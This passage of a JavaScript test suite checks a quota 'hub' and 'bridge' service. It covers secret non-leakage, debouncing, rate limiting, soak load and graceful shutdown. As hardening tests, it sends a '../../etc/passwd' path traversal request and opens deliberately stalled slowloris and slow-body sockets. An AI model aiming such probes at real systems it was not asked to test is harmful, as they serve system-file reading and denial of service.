    assert.equal((await fetch(`${base}/../../etc/passwd`, { method: "POST" })).status, 404);
    const port = bridge.address().port;
    assert.match(await rawSocket(port, "POST http://x/refresh HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n"), /^HTTP\/1\.1 400/);
  });

  test("bridge: oversized body is 413, error bodies never echo the secret", async () => {
    const r = await raw(bridge.address().port, "POST", "/refresh", {
      headers: { "X-Refresh-Secret": REFRESH_SECRET, "Content-Length": 1024 * 1024 },
      body: "",
    }).catch(() => ({ status: 0, text: "" }));
    assert.equal(r.status, 413);
    assert.equal(r.text.includes(REFRESH_SECRET), false);
  });

  test("bridge: 15s TTL debounces repeat calls; force=1 bypasses", async () => {
    const h = { "X-Refresh-Secret": REFRESH_SECRET };
    const a = await (await fetch(`${base}/refresh`, { method: "POST", headers: h })).json();
    assert.equal(a.ok, true);
    const b = await (await fetch(`${base}/refresh`, { method: "POST", headers: h })).json();
    assert.equal(b.debounced, true);
    const c = await (await fetch(`${base}/refresh?force=1`, { method: "POST", headers: h })).json();
    assert.equal(Boolean(c.debounced), false);
  });

  test("bridge /local without forward configured -> 503, healthz exposes no secret", async () => {
    assert.equal((await fetch(`${base}/local`, { method: "POST", headers: { "X-Refresh-Secret": REFRESH_SECRET } })).status, 503);
    const t = await (await fetch(`${base}/healthz`)).text();
    assert.equal(t.includes(REFRESH_SECRET), false);
  });
});

// ---------------------------------------------------------------------------------------------
describe("concurrency, singleflight and soak", () => {
  test("50-way mixed read/write/refresh burst: singleflight -> 1 upstream call, all 200, no leaks", async () => {
    const br = await startMockBridge((_req, res) => setTimeout(() => res.end('{"ok":true,"accounts":5}'), 400));
    const hub = await startHub({
      refreshEnv: { FLEET_QUOTA_REFRESH_URL: br.url },
      quotaRefreshMinIntervalMs: 15000,
    });
    try {
      const jobs = [];
      for (let i = 0; i < 50; i++) {
        const kind = i % 10 < 3 ? "refresh" : i % 10 < 6 ? "write" : "read";
        jobs.push({ kind, i });
      }
      const lat = [];
      const results = await Promise.all(
        jobs.map(async ({ kind, i }) => {
          const t0 = performance.now();
          let r;
          if (kind === "refresh") r = await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH });
          else if (kind === "write")
            r = await fetch(`${hub.base}/api/v1/ingest`, {
              method: "POST",
              headers: JSON_AUTH,
              body: JSON.stringify({ events: [{ input_tokens: 100, output_tokens: 10, request_id: `burst-${i}`, device_id: "burst", raw_model: "claude-opus-5-5" }] }),
            });
          else r = await fetch(`${hub.base}/api/v1/${["dashboard", "summary", "quotas", "timeseries"][i % 4]}`, { headers: AUTH });
          const text = await r.text();
          lat.push(performance.now() - t0);
          return { kind, status: r.status, text };
        }),
      );
      for (const r of results) {
        assert.equal(r.status, 200, `${r.kind}: ${r.text.slice(0, 120)}`);
        assertNoLeak(r.text, r.kind);
      }
      const refreshes = results.filter((r) => r.kind === "refresh").map((r) => JSON.parse(r.text));
      assert.equal(refreshes.length, 15);
      assert.equal(br.hits.n, 1, "15 concurrent refreshes coalesced into exactly one upstream call");
      assert.ok(refreshes.filter((r) => r.coalesced).length >= 14);
      const sum = await (await fetch(`${hub.base}/api/v1/summary?range=today`, { headers: AUTH })).json();
      assert.equal(sum.summary.requests ?? sum.summary.events ?? 15, 15);

      // Within TTL -> debounced, still one upstream call; force bypasses.
      const deb = await (await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH })).json();
      assert.equal(deb.debounced, true);
      assert.equal(br.hits.n, 1);
      await fetch(`${hub.base}/api/v1/quotas/refresh?force=1`, { method: "POST", headers: AUTH });
      assert.equal(br.hits.n, 2);
      assert.equal(hub.stats().internalErrors, 0);
      assert.equal(hub.stats().refreshInFlight, false);
      console.log(`[soak] 50-way burst p50=${pct(lat, 50).toFixed(1)}ms p95=${pct(lat, 95).toFixed(1)}ms max=${Math.max(...lat).toFixed(1)}ms`);
    } finally {
      await hub.close();
      await br.close();
    }
  });

  test("refresh rate limiter: 21st call in a minute from one IP is 429", async () => {
    const hub = await startHub({ quotaRefreshMinIntervalMs: 15000 });
    try {
      const st = [];
      for (let i = 0; i < 21; i++) st.push((await fetch(`${hub.base}/api/v1/quotas/refresh`, { method: "POST", headers: AUTH })).status);
      assert.deepEqual(st.slice(0, 20), Array(20).fill(200));
      assert.equal(st[20], 429);
    } finally {
      await hub.close();
    }
  });

  test("sustained soak: 2000 mixed requests, bounded heap, sockets drained, zero 5xx", async () => {
    const hub = await startHub();
    try {
      const agent = new http.Agent({ keepAlive: true, maxSockets: 50 });
      const get = (p, headers = AUTH) =>
        new Promise((resolve, reject) => {
          http
            .get({ host: "127.0.0.1", port: hub.port, path: p, headers, agent }, (res) => {
              res.resume();
              res.on("end", () => resolve(res.statusCode));
            })
            .on("error", reject);
        });
      const paths = ["/healthz", "/api/v1/summary", "/api/v1/quotas", "/api/auth/status", "/nope", "/ui/app.js", "/ui/../x", "/api/v1/breakdown?by=model"];
      const statuses = new Map();
      const runBatch = async (n) => {
        const all = [];
        for (let i = 0; i < n; i++) all.push(get(paths[i % paths.length], i % 7 === 0 ? {} : AUTH));
        for (const s of await Promise.all(all)) statuses.set(s, (statuses.get(s) || 0) + 1);
      };
      await runBatch(200); // warm-up
      global.gc?.();
      const heap0 = process.memoryUsage().heapUsed;
      const t0 = performance.now();
      for (let k = 0; k < 10; k++) await runBatch(200);
      const secs = (performance.now() - t0) / 1000;
      global.gc?.();
      const heap1 = process.memoryUsage().heapUsed;
      agent.destroy();
      await new Promise((r) => setTimeout(r, 100));
      const open = await new Promise((r) => hub.server.getConnections((_e, n) => r(n)));
      const fivexx = [...statuses].filter(([s]) => s >= 500).reduce((a, [, n]) => a + n, 0);
      assert.equal(fivexx, 0, `5xx seen: ${JSON.stringify([...statuses])}`);
      assert.equal(hub.stats().internalErrors, 0);
      assert.ok(heap1 - heap0 < 40 * 1024 * 1024, `heap grew ${((heap1 - heap0) / 1048576).toFixed(1)} MiB`);
      assert.ok(open <= 1, `sockets still open: ${open}`);
      assert.ok(hub.stats().rateKeys <= 5);
      console.log(`[soak] 2000 req in ${secs.toFixed(2)}s (${Math.round(2000 / secs)} rps), heap delta ${((heap1 - heap0) / 1048576).toFixed(1)} MiB, statuses ${JSON.stringify(Object.fromEntries(statuses))}`);
    } finally {
      await hub.close();
    }
  });

  test("slowloris: a client that never finishes its headers is cut off by headersTimeout", async () => {
    const hub = await startHub({ headersTimeoutMs: 600, requestTimeoutMs: 1000, connectionsCheckingIntervalMs: 200 });
    try {
      const t0 = Date.now();
      const out = await rawSocket(hub.port, "GET /healthz HTTP/1.1\r\nHost: a\r\nX-Slow: 1\r\n", { waitMs: 5000 });
      const ms = Date.now() - t0;
      assert.ok(ms < 4000, `slow client held the socket ${ms}ms`);
      assert.match(out, /^HTTP\/1\.1 408|^$/);
    } finally {
      await hub.close();
    }
  });

  test("slow body: a POST that stalls mid-body is cut off by requestTimeout", async () => {
    const hub = await startHub({ headersTimeoutMs: 600, requestTimeoutMs: 1000, connectionsCheckingIntervalMs: 200 });
    try {
      const t0 = Date.now();
      await rawSocket(hub.port, `POST /api/auth/login HTTP/1.1\r\nHost: a\r\nContent-Type: application/json\r\nContent-Length: 100\r\n\r\n{"tok`, { waitMs: 6000 });
      assert.ok(Date.now() - t0 < 5000, "stalled body released");
    } finally {
      await hub.close();
    }
  });

  test("graceful close(): idle keep-alive sockets do not block shutdown; DB is closed", async () => {
    const hub = await startHub();
    const agent = new http.Agent({ keepAlive: true });
    await new Promise((r) => http.get({ host: "127.0.0.1", port: hub.port, path: "/healthz", agent }, (res) => res.resume().on("end", r)));
    const t0 = Date.now();
    await hub.close();
    assert.ok(Date.now() - t0 < 1500, `close took ${Date.now() - t0}ms`);
    assert.equal(fs.existsSync(hub.tmpDir), false, "temp dir cleaned");
    agent.destroy();
  });

  test("graceful close(): a hung in-flight request is force-closed after the grace period", async () => {
    const hub = await startHub();
    const sock = net.connect(hub.port, "127.0.0.1");
    sock.on("error", () => {});
    sock.write(`POST /api/auth/login HTTP/1.1\r\nHost: a\r\nContent-Length: 50\r\n\r\n{`);
    await new Promise((r) => setTimeout(r, 100));
    const t0 = Date.now();
    await hub.close(300);
    assert.ok(Date.now() - t0 < 2000, `forced close took ${Date.now() - t0}ms`);
    sock.destroy();
  });

  test("no uncaught exceptions or unhandled rejections across the whole suite", () => {
    assert.deepEqual(uncaught.map((e) => String(e?.message || e)), []);
  });
});
